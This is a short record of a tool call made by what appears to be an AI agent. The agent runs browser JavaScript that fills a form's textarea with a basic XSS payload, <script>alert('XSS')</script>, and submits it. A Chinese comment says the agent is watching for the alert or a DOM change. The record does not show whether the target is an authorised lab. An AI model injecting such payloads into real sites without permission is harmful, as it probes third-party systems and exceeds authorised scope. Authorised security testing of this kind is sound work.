# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 观察alert是否触发或页面DOM变化","directly_call_identifier":"submit_alert_xss_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"js":"\u003c|TOOL_PARAM_js_fvAc|\u003e\n(function(){\n  var textarea = document.querySelector('textarea[name=name]');\n  if(!textarea) return JSON.stringify({error:'textarea not found'});\n  textarea.value = \"\u003cscript\u003ealert('XSS')\u003c/script\u003e\";\n  var form = document.querySelector('form.box-form');\n  if(form) { form.submit(); return JSON.stringify({status:'submitted', payload:'\u003cscript\u003ealert(\\'XSS\\')\u003c/script\u003e'}); }\n  return JSON.stringify({error:'form not found'});\n})()\n\u003c|TOOL_PARAM_js_END_fvAc|\u003e","op":"eval","session":"ai-browser"}}
```

